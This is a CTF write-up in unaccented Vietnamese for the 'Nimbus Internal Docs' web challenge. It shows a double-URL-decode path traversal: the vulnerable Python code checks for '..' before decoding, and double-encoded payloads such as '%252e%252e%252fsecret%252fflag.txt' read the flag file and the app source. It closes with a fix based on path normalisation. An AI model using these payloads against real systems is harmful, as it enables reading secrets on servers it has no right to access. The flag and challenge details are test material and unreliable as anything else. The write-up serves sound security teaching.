# Nimbus Internal Docs Write-up

## Thong tin challenge

- Ten bai: `Nimbus Internal Docs - Kiem tra kho tai lieu`
- Loai: Web
- Muc tieu: doc duoc tai lieu noi bo va lay flag tu service dang chay
- Flag: `FCTF{double_decode_path_traversal_3of5}`

## Tong quan lo hong

Challenge bi loi path traversal do `double decode`.

Ung dung kiem tra input `asset` truoc khi decode URL, nhung lai `unquote()` gia tri nay sau do roi moi mo file. Vi vay ta co the gui payload double-encoded de vuot qua bo loc, sau cung bien thanh `../secret/flag.txt` o buoc su dung thuc te.

## Step 1. Khao sat giao dien va endpoint

Tu de bai va giao dien web, ta co cac endpoint:

- `GET /`
- `GET /kb/<slug>`
- `GET /support/tool?asset=<asset_key>`
- `GET /support/raw?asset=<asset_key>`

Trang `Support Attachment Preview` cho biet:

- chi chap nhan `relative asset key`
- ho tro `legacy URL-encoded values`

Bai `Billing Service Release Note` co dong:

```text
Migrated old archive connector to support legacy URL-encoded asset keys.
Security hardening review is still pending for legacy decode compatibility mode.
```

Day la dau hieu rat ro rang cho mot bug lien quan toi URL decode va path handling.

## Step 2. Thu path traversal thong thuong

Thu cac payload co ban:

```text
../flag.txt
..%2fflag.txt
kb/../../flag.txt
```

Ket qua deu bi chan:

```text
blocked by path policy
```

Nghia la server co kiem tra `..`, nhung chua chac da kiem tra dung thoi diem.

## Step 3. Thu bypass bang double URL encoding

Payload khai thac:

```text
%252e%252e%252fsecret%252fflag.txt
```

Qua trinh bien doi:

```text
Input ban dau:
%252e%252e%252fsecret%252fflag.txt

Sau lan decode thu nhat:
%2e%2e%2fsecret%2fflag.txt

Sau lan decode thu hai:
../secret/flag.txt
```

Y nghia:

- bo loc kiem tra tren gia tri chua decode het, nen khong thay chuoi `..`
- den luc `unquote()` trong app chay, payload moi bien thanh path traversal that su

Neu file dang doc nam duoi `PUBLIC_DIR = /app/public`, thi:

```text
../secret/flag.txt
```

se tro thanh:

```text
/app/secret/flag.txt
```

## Step 4. Xac nhan bang cach doc source code

Sau khi co path traversal, co the doc source cua app. Vi du:

```text
/support/tool?asset=%252e%252e%252fapp.py
```

Doan code quan trong:

```python
def render_asset_preview(raw_asset: str) -> tuple[int, str]:
    if raw_asset.startswith("/") or ".." in raw_asset:
        return 403, "blocked by path policy"

    decoded_asset = unquote(raw_asset)
    target_path = os.path.join(PUBLIC_DIR, decoded_asset)

    with open(target_path, "r", encoding="utf-8") as handle:
        return 200, handle.read()
```

Phan tich:

1. `raw_asset` duoc check truoc
2. `decoded_asset = unquote(raw_asset)` duoc thuc hien sau
3. file duoc mo tu gia tri da decode

Day chinh la loi `check-use mismatch`:

- check mot gia tri
- nhung lai su dung mot gia tri khac sau khi decode

## Step 5. Xac dinh vi tri file flag

Sau khi da doc duoc source, co the tiep tuc traverse cac file noi bo. Trong challenge nay, file flag nam tai:

```text
../secret/flag.txt
```

Payload cuoi cung:

```text
/support/tool?asset=%252e%252e%252fsecret%252fflag.txt
```

Ket qua:

```text
FCTF{double_decode_path_traversal_3of5}
```

## Step 6. Script khai thac

Script da duoc viet tai:

- [solve.py](</d:/ctf/iahn/Nimbus Internal Docs/solve.py>)

Script log ro tung buoc:

1. parse gateway
2. giai thich double decode
3. bootstrap session qua gateway
4. gui payload traversal
5. parse preview va lay flag

Chay script:

```powershell
cd "d:\ctf\iahn\Nimbus Internal Docs"
python solve.py
```

Neu token thay doi:

```powershell
python solve.py --gateway "gateway.sanchoi.iahn.hanoi.vn:30038?fctftoken=..."
```

## Step 7. Tai sao `/support/raw` va `/support/tool` deu dinh?

Ca hai endpoint deu goi chung:

```python
render_asset_preview(asset)
```

Nen ve ban chat, bug nam trong ham xu ly file chung. Su khac nhau chi la cach hien thi ket qua:

- `/support/raw` tra plain text
- `/support/tool` render qua HTML template

## Step 8. Nguyen nhan goc re

Van de khong phai chi la co `..` hay khong, ma la thu tu xu ly:

- kiem tra input tho
- decode sau
- mo file tu du lieu da decode

Khi he thong ho tro legacy encoded input, kieu check nhu:

```python
".." in raw_asset
```

la khong du.

## Step 9. Cach fix

Huong fix an toan:

1. decode dung mot lan
2. normalize path
3. doi sang absolute path
4. xac minh path cuoi cung van nam trong thu muc cho phep

Vi du:

```python
decoded_asset = unquote(raw_asset)
normalized = os.path.normpath(decoded_asset)
target_path = os.path.abspath(os.path.join(PUBLIC_DIR, normalized))
public_root = os.path.abspath(PUBLIC_DIR)

if not target_path.startswith(public_root + os.sep):
    abort(403)
```

Ngoai ra:

- nen tu choi duong dan tuyet doi
- nen tu choi separator la bien the la
- khong nen dua vao blacklist don gian nhu `".." in input"`

## Ket luan

Day la mot bai path traversal kha dien hinh, nhung co them twist la `double URL decoding`.

Y tuong quan trong nhat:

1. nhin clue `legacy URL-encoded values`
2. nghi den check-truoc-decode-sau
3. dung payload double-encoded de vuot qua bo loc
4. doc file noi bo va lay flag

Flag cuoi cung:

```text
FCTF{double_decode_path_traversal_3of5}
```
